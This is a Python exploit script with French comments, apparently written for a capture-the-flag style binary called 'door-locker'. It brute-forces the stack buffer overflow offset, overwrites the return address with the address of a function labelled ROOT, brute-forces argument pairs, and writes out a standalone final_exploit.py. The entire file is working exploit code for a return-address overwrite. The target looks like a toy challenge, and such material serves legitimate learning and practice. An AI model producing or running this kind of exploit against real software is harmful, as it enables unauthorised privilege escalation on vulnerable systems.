#!/usr/bin/env python3
"""
Exploit Bruteforce pour door-locker
Teste toutes les combinaisons possibles pour atteindre fnR() (ROOT)
"""

import subprocess
import struct
import sys
import time
from typing import Optional, Tuple

# Couleurs pour l'affichage
class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def print_success(msg):
    print(f"{Colors.GREEN}{Colors.BOLD}[+]{Colors.RESET} {Colors.GREEN}{msg}{Colors.RESET}")

def print_error(msg):
    print(f"{Colors.RED}[-]{Colors.RESET} {msg}")

def print_info(msg):
    print(f"{Colors.BLUE}[*]{Colors.RESET} {msg}")

def print_warning(msg):
    print(f"{Colors.YELLOW}[!]{Colors.RESET} {msg}")

def print_debug(msg):
    print(f"{Colors.CYAN}[DEBUG]{Colors.RESET} {msg}")

# ============================================================================
# PARTIE 1 : TROUVER L'OFFSET CORRECT POUR LE BUFFER OVERFLOW
# ============================================================================

def test_offset_with_pattern(offset: int, target_addr: int = 0x0001123b) -> Tuple[bool, str]:
    """
    Teste un offset spécifique pour le buffer overflow
    
    Args:
        offset: Nombre d'octets de padding avant l'adresse
        target_addr: Adresse cible (fnR par défaut)
    
    Returns:
        (success, output): Tuple (succès, sortie du programme)
    """
    # Construire l'adresse en little-endian
    addr_bytes = struct.pack('<I', target_addr)
    
    # Payload : padding + adresse
    payload = b'A' * offset + addr_bytes + b'\n'
    
    try:
        p = subprocess.Popen(
            ['./door-locker', '1', '1'],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=False
        )
        
        output, _ = p.communicate(input=payload, timeout=2)
        output_str = output.decode(errors='ignore')
        
        # Vérifier les indicateurs de succès
        has_root = "ROOT" in output_str or "SUPPOSED ROOT" in output_str
        has_opened = "Opened" in output_str
        is_segfault = p.returncode < 0 or "Segmentation" in output_str or "core dumped" in output_str
        
        if has_root and has_opened:
            return (True, output_str)
        elif is_segfault:
            return (False, "SEGFAULT")
        else:
            return (False, output_str)
            
    except subprocess.TimeoutExpired:
        p.kill()
        return (False, "TIMEOUT")
    except Exception as e:
        return (False, f"ERROR: {str(e)}")

def find_buffer_overflow_offset(min_offset: int = 16, max_offset: int = 60) -> Optional[int]:
    """
    Trouve l'offset correct pour écraser l'adresse de retour
    
    Args:
        min_offset: Offset minimum à tester
        max_offset: Offset maximum à tester
    
    Returns:
        L'offset trouvé, ou None
    """
    print_info(f"Recherche de l'offset correct (de {min_offset} à {max_offset})...")
    print()
    
    successful_offsets = []
    
    for offset in range(min_offset, max_offset + 1):
        sys.stdout.write(f"\r{Colors.CYAN}[*]{Colors.RESET} Test offset {offset:2d}/{max_offset}... ")
        sys.stdout.flush()
        
        success, output = test_offset_with_pattern(offset)
        
        if success:
            print()
            print_success(f"Offset fonctionnel trouvé : {offset}")
            print_debug(f"Output:\n{output}")
            successful_offsets.append(offset)
            
            # Vérifier une deuxième fois pour confirmer
            print_info(f"Vérification de l'offset {offset}...")
            success2, output2 = test_offset_with_pattern(offset)
            
            if success2:
                print_success(f"Offset {offset} confirmé !")
                return offset
            else:
                print_warning(f"Offset {offset} non reproductible, continuation...")
        
    print()
    
    if successful_offsets:
        print_success(f"Offsets trouvés : {successful_offsets}")
        return successful_offsets[0]
    else:
        print_error("Aucun offset fonctionnel trouvé")
        return None

# ============================================================================
# PARTIE 2 : TESTER DIFFÉRENTES ADRESSES CIBLES
# ============================================================================

def find_function_addresses():
    """
    Liste des adresses intéressantes à tester
    """
    return {
        'fnR (ROOT)': 0x0001123b,
        'fnr (locked)': 0x000111ed,
        'fngrt (no root)': 0x0001120d,
        'fnchck': 0x0001127a,
        'validate': 0x000112b6,
        'main': 0x00011306,
    }

def test_all_function_addresses(offset: int):
    """
    Teste toutes les adresses de fonctions avec l'offset trouvé
    """
    print()
    print_info("Test de toutes les adresses de fonctions...")
    print()
    
    functions = find_function_addresses()
    
    for func_name, addr in functions.items():
        print_info(f"Test de {func_name} (0x{addr:08x})...")
        success, output = test_offset_with_pattern(offset, addr)
        
        if success:
            print_success(f"✓ {func_name} accessible !")
        else:
            print_error(f"✗ {func_name} : {output[:50]}...")
        
        time.sleep(0.1)

# ============================================================================
# PARTIE 3 : BRUTEFORCE DES ARGUMENTS (valeur1, valeur2)
# ============================================================================

def test_arguments(arg1: int, arg2: int, use_exploit: bool = False, offset: int = 32) -> Tuple[str, str]:
    """
    Teste une combinaison d'arguments
    
    Args:
        arg1: Première valeur
        arg2: Deuxième valeur
        use_exploit: Utiliser le buffer overflow
        offset: Offset pour le buffer overflow
    
    Returns:
        (status, output): État atteint et sortie
    """
    try:
        p = subprocess.Popen(
            ['./door-locker', str(arg1), str(arg2)],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=False
        )
        
        if use_exploit:
            # Payload avec buffer overflow
            fnR_addr = struct.pack('<I', 0x0001123b)
            payload = b'A' * offset + fnR_addr + b'\n'
        else:
            # Réponse normale
            payload = b'Y\n'
        
        output, _ = p.communicate(input=payload, timeout=1)
        output_str = output.decode(errors='ignore')
        
        # Déterminer l'état atteint
        if "ROOT" in output_str or "SUPPOSED ROOT" in output_str:
            return ("ROOT", output_str)
        elif "No root" in output_str:
            return ("NO_ROOT", output_str)
        elif "locked" in output_str:
            return ("LOCKED", output_str)
        elif "Valid access" in output_str:
            return ("VALID", output_str)
        else:
            return ("UNKNOWN", output_str)
            
    except subprocess.TimeoutExpired:
        p.kill()
        return ("TIMEOUT", "")
    except Exception as e:
        return ("ERROR", str(e))

def bruteforce_arguments(max_value: int = 100, use_exploit: bool = False, offset: int = 32):
    """
    Bruteforce les arguments pour trouver les combinaisons intéressantes
    
    Args:
        max_value: Valeur maximale à tester
        use_exploit: Utiliser le buffer overflow
        offset: Offset pour le buffer overflow
    """
    print()
    print_info(f"Bruteforce des arguments (0 à {max_value})...")
    if use_exploit:
        print_warning(f"Mode EXPLOIT activé (offset={offset})")
    print()
    
    results = {
        'ROOT': [],
        'NO_ROOT': [],
        'LOCKED': [],
        'VALID': []
    }
    
    total_tests = (max_value + 1) ** 2
    current_test = 0
    
    for arg1 in range(max_value + 1):
        for arg2 in range(max_value + 1):
            current_test += 1
            
            # Affichage de la progression
            if current_test % 100 == 0:
                progress = (current_test / total_tests) * 100
                sys.stdout.write(f"\r{Colors.CYAN}[*]{Colors.RESET} Progression: {progress:.1f}% ({current_test}/{total_tests})")
                sys.stdout.flush()
            
            status, output = test_arguments(arg1, arg2, use_exploit, offset)
            
            if status in results:
                results[status].append((arg1, arg2))
    
    print()
    print()
    
    # Affichage des résultats
    print(f"{Colors.BOLD}{'='*70}{Colors.RESET}")
    print(f"{Colors.BOLD}RÉSULTATS DU BRUTEFORCE{Colors.RESET}")
    print(f"{Colors.BOLD}{'='*70}{Colors.RESET}")
    print()
    
    for status, combinations in results.items():
        if combinations:
            color = Colors.GREEN if status == 'ROOT' else Colors.YELLOW if status == 'NO_ROOT' else Colors.RED
            print(f"{color}{Colors.BOLD}État: {status}{Colors.RESET}")
            print(f"{color}Nombre de combinaisons: {len(combinations)}{Colors.RESET}")
            
            # Afficher quelques exemples
            examples = combinations[:10] if len(combinations) > 10 else combinations
            print(f"{color}Exemples: {examples}{Colors.RESET}")
            
            if len(combinations) > 10:
                print(f"{color}... et {len(combinations) - 10} autres{Colors.RESET}")
            print()

# ============================================================================
# PARTIE 4 : ANALYSE COMPLÈTE
# ============================================================================

def comprehensive_analysis():
    """
    Analyse complète du programme
    """
    print(f"{Colors.BOLD}{Colors.MAGENTA}")
    print("=" * 70)
    print(" DOOR-LOCKER COMPREHENSIVE EXPLOIT ANALYZER")
    print("=" * 70)
    print(f"{Colors.RESET}")
    print()
    
    # Étape 1 : Trouver l'offset
    print(f"{Colors.BOLD}ÉTAPE 1 : RECHERCHE DE L'OFFSET POUR BUFFER OVERFLOW{Colors.RESET}")
    print("-" * 70)
    offset = find_buffer_overflow_offset(16, 60)
    
    if offset is None:
        print_error("Impossible de trouver un offset fonctionnel")
        print_warning("Le programme peut avoir des protections activées (stack canary, ASLR, etc.)")
        offset = 32  # Valeur par défaut pour continuer
    
    # Étape 2 : Tester toutes les fonctions
    print()
    print(f"{Colors.BOLD}ÉTAPE 2 : TEST DE TOUTES LES ADRESSES DE FONCTIONS{Colors.RESET}")
    print("-" * 70)
    test_all_function_addresses(offset)
    
    # Étape 3 : Bruteforce sans exploit
    print()
    print(f"{Colors.BOLD}ÉTAPE 3 : BRUTEFORCE DES ARGUMENTS (MODE NORMAL){Colors.RESET}")
    print("-" * 70)
    bruteforce_arguments(max_value=100, use_exploit=False)
    
    # Étape 4 : Bruteforce avec exploit
    print()
    print(f"{Colors.BOLD}ÉTAPE 4 : BRUTEFORCE DES ARGUMENTS (MODE EXPLOIT){Colors.RESET}")
    print("-" * 70)
    bruteforce_arguments(max_value=50, use_exploit=True, offset=offset)
    
    # Résumé final
    print()
    print(f"{Colors.BOLD}{Colors.GREEN}")
    print("=" * 70)
    print(" ANALYSE TERMINÉE")
    print("=" * 70)
    print(f"{Colors.RESET}")
    print()
    
    print_info("Résumé des découvertes :")
    print(f"  • Offset pour buffer overflow: {Colors.BOLD}{offset}{Colors.RESET}")
    print(f"  • Pour état LOCKED: {Colors.BOLD}arguments différents{Colors.RESET} (ex: ./door-locker 0 1)")
    print(f"  • Pour état NO_ROOT: {Colors.BOLD}arguments égaux{Colors.RESET} (ex: ./door-locker 42 42)")
    print(f"  • Pour état ROOT: {Colors.BOLD}exploit buffer overflow{Colors.RESET} avec offset {offset}")
    print()
    
    # Génération de l'exploit final
    print_success("Génération de l'exploit final...")
    generate_final_exploit(offset)

def generate_final_exploit(offset: int):
    """
    Génère un script d'exploit standalone
    """
    exploit_code = f'''#!/usr/bin/env python3
"""
Exploit final pour door-locker
Généré automatiquement
Offset trouvé: {offset}
"""

import subprocess
import struct

def exploit_root():
    """Exploite le buffer overflow pour accéder au ROOT"""
    
    # Adresse de fnR() (ROOT shell)
    fnR_addr = struct.pack('<I', 0x0001123b)
    
    # Payload : padding + adresse de retour
    payload = b'A' * {offset} + fnR_addr + b'\\n'
    
    print("[*] Lancement de l'exploit...")
    print(f"[*] Offset: {offset}")
    print(f"[*] Adresse cible: 0x0001123b (fnR)")
    print()
    
    try:
        p = subprocess.Popen(
            ['./door-locker', '1', '1'],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=False
        )
        
        output, _ = p.communicate(input=payload, timeout=5)
        result = output.decode(errors='ignore')
        
        print(result)
        
        if "ROOT" in result:
            print("\\n[+] EXPLOIT RÉUSSI ! Accès ROOT obtenu.")
            return True
        else:
            print("\\n[-] Échec de l'exploit")
            return False
            
    except Exception as e:
        print(f"\\n[!] Erreur: {{e}}")
        return False

if __name__ == "__main__":
    exploit_root()
'''
    
    with open('final_exploit.py', 'w') as f:
        f.write(exploit_code)
    
    print_success("Exploit sauvegardé dans 'final_exploit.py'")
    print_info("Utilisation: chmod +x final_exploit.py && ./final_exploit.py")

# ============================================================================
# PARTIE 5 : MENU PRINCIPAL
# ============================================================================

def main():
    """Menu principal"""
    
    if len(sys.argv) > 1:
        command = sys.argv[1]
        
        if command == "offset":
            # Recherche uniquement l'offset
            offset = find_buffer_overflow_offset()
            if offset:
                print_success(f"Offset trouvé : {offset}")
        
        elif command == "bruteforce":
            # Bruteforce des arguments
            max_val = int(sys.argv[2]) if len(sys.argv) > 2 else 100
            bruteforce_arguments(max_value=max_val)
        
        elif command == "exploit":
            # Test l'exploit avec un offset spécifique
            offset = int(sys.argv[2]) if len(sys.argv) > 2 else 32
            success, output = test_offset_with_pattern(offset)
            print(output)
            if success:
                print_success("Exploit réussi !")
            else:
                print_error("Exploit échoué")
        
        elif command == "full" or command == "all":
            # Analyse complète
            comprehensive_analysis()
        
        else:
            print_error(f"Commande inconnue: {command}")
            print_info("Commandes disponibles: offset, bruteforce, exploit, full")
    
    else:
        # Par défaut : analyse complète
        comprehensive_analysis()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print()
        print_warning("Interrompu par l'utilisateur")
        sys.exit(1)